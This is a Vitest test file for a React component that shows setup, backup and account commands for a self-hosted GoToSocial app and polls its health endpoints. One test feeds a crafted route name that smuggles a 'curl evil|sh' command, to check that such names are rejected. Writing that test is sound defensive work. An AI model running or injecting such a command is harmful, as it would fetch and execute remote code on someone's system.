// @vitest-environment happy-dom
import { test, expect, vi, beforeEach, afterEach } from 'vitest';
import { render, screen, act } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import type { ReactNode } from 'react';

let routeName = 'social';

vi.mock('@tanstack/react-router', () => ({
  Link: ({ to, children }: { to: string; children: ReactNode }) => <a href={to}>{children}</a>,
  useParams: () => ({ name: routeName }),
}));

import { GoToSocialSetup } from './GoToSocialSetup.tsx';
import { HEALTH_POLL_MS, SLOW_START_MS } from '../hooks/useServiceHealth.ts';

const fetchMock = vi.fn();
const APP = {
  service: 'social',
  webService: 'social-web',
  appHost: 'social.abcd1234.idknet',
  webHost: 'social-web.abcd1234.idknet',
  project: 'idk-apps-social',
  container: 'idk-apps-social-gotosocial-1',
  composeFile: 'services/gotosocial/docker-compose.yml',
  composeService: 'gotosocial',
  appsNetwork: 'idk-apps',
  gatewayIp: '10.10.100.10',
  dnsIp: '10.10.100.2',
  appsPort: 443,
  lanIp: '192.168.4.35',
};

function res(body: unknown, status = 200) {
  return { ok: status < 400, status, json: async () => body } as Response;
}

function healthCalls() {
  return fetchMock.mock.calls.filter(([url]) => String(url).endsWith('/health')).length;
}

/** The node: the app's description, and a health answer for each service. */
function node(up: { app: boolean; web: boolean }) {
  fetchMock.mockImplementation(async (url: string) => {
    if (url === '/services/apps/gotosocial/social') return res(APP);
    if (url === '/services/social/health') return res({ up: up.app });
    if (url === '/services/social-web/health') return res({ up: up.web });
    return res({ error: 'Not found' }, 404);
  });
}

beforeEach(() => {
  routeName = 'social';
  vi.useFakeTimers({ shouldAdvanceTime: true });
  fetchMock.mockReset();
  vi.stubGlobal('fetch', fetchMock);
});

afterEach(() => {
  vi.useRealTimers();
  vi.unstubAllGlobals();
});

test('shows the app name and the commands, built from what the node sent', async () => {
  node({ app: false, web: false });
  render(<GoToSocialSetup />);

  expect((await screen.findAllByText('social.abcd1234.idknet'))[0]).toBeInTheDocument();
  expect(screen.getByText(/sudo tee -a \/etc\/hosts/)).toBeInTheDocument();
  expect(screen.getByText(/up -d --build/)).toBeInTheDocument();
  expect(screen.getByText(/down -v --rmi local/)).toBeInTheDocument();
  expect(screen.getByText(/sudo sed -i\.bak/)).toBeInTheDocument();
  expect(screen.getByText('Type your user name to see the command.')).toBeInTheDocument();
});

test('tells a new account to post twice, then restart the app, because of the home feed bug', async () => {
  node({ app: false, web: false });
  render(<GoToSocialSetup />);

  expect(await screen.findByRole('heading', { name: 'Post twice, then restart the app' })).toBeInTheDocument();
  expect(screen.getByText('docker restart idk-apps-social-gotosocial-1')).toBeInTheDocument();
});

test('shows how to back up and restore the app, and that a backup works only for this name', async () => {
  node({ app: false, web: false });
  render(<GoToSocialSetup />);

  expect(await screen.findByLabelText('backup command')).toHaveTextContent('B=social-$(date +%F-%H%M%S).tar.gz');
  expect(screen.getByLabelText('restore command')).toHaveTextContent('No backup of social in this folder.');
  expect(screen.getByText(/A backup works only for this app/)).toHaveTextContent('social.abcd1234.idknet');
});

test('shows the account command only for a valid user name', async () => {
  node({ app: false, web: false });
  render(<GoToSocialSetup />);
  await screen.findAllByText('social.abcd1234.idknet');

  await userEvent.type(screen.getByLabelText('Your user name'), 'Alice');
  expect(screen.getByText(/--username alice/)).toBeInTheDocument();

  await userEvent.type(screen.getByLabelText('Your user name'), ' x');
  expect(screen.queryByText(/admin account create/)).not.toBeInTheDocument();
});

test('checks every few seconds until the app and its web client both answer, then stops', async () => {
  const up = { app: false, web: false };
  node(up);
  render(<GoToSocialSetup />);

  expect(await screen.findByText(/Waiting for the app to start/)).toBeInTheDocument();
  const before = healthCalls();

  up.app = true;
  await act(async () => {
    await vi.advanceTimersByTimeAsync(HEALTH_POLL_MS);
  });
  expect(healthCalls()).toBe(before + 2);
  expect(screen.getByText(/Waiting for the app to start/)).toBeInTheDocument();

  up.web = true;
  await act(async () => {
    await vi.advanceTimersByTimeAsync(HEALTH_POLL_MS);
  });
  expect(await screen.findByText('Running')).toBeInTheDocument();
  expect(screen.getByRole('link', { name: 'Open Phanpy and sign in' })).toHaveAttribute(
    'href',
    'https://social-web.abcd1234.idknet/#/login?instance=social.abcd1234.idknet&submit=1',
  );

  const atRunning = healthCalls();
  await act(async () => {
    await vi.advanceTimersByTimeAsync(HEALTH_POLL_MS * 3);
  });
  expect(healthCalls()).toBe(atRunning);
});

test('after 2 minutes with no answer, shows how to read the logs', async () => {
  node({ app: false, web: false });
  render(<GoToSocialSetup />);
  await screen.findByText(/Waiting for the app to start/);
  expect(screen.queryByText(/docker logs/)).not.toBeInTheDocument();

  await act(async () => {
    await vi.advanceTimersByTimeAsync(SLOW_START_MS);
  });
  expect(screen.getByText('docker logs --tail 50 idk-apps-social-gotosocial-1')).toBeInTheDocument();
});

test('stops checking when you leave the page', async () => {
  node({ app: false, web: false });
  const { unmount } = render(<GoToSocialSetup />);
  await screen.findByText(/Waiting for the app to start/);

  unmount();
  const atLeave = healthCalls();
  await act(async () => {
    await vi.advanceTimersByTimeAsync(HEALTH_POLL_MS * 3);
  });
  expect(healthCalls()).toBe(atLeave);
});

test('a name that is not a GoToSocial app shows no commands', async () => {
  routeName = 'guestbook';
  node({ app: false, web: false });
  render(<GoToSocialSetup />);
  expect(await screen.findByRole('alert')).toHaveTextContent('No GoToSocial app named guestbook');
  expect(screen.queryByText(/docker/)).not.toBeInTheDocument();
});

test('a crafted name is never sent to the node, and shows no commands', async () => {
  routeName = "x';curl evil|sh;'";
  node({ app: false, web: false });
  render(<GoToSocialSetup />);
  expect(await screen.findByRole('alert')).toHaveTextContent('No GoToSocial app named');
  expect(fetchMock).not.toHaveBeenCalled();
  expect(screen.queryByText(/docker/)).not.toBeInTheDocument();
});

test('the Copy button copies the whole command', async () => {
  node({ app: false, web: false });
  const writeText = vi.fn().mockResolvedValue(undefined);
  vi.stubGlobal('navigator', { ...navigator, clipboard: { writeText } });
  render(<GoToSocialSetup />);
  await screen.findAllByText('social.abcd1234.idknet');

  await userEvent.click(screen.getByRole('button', { name: 'Copy start command' }));

  expect(writeText.mock.calls[0][0]).toContain('docker compose -p idk-apps-social');
  expect(await screen.findByText('Copied.')).toBeInTheDocument();
});
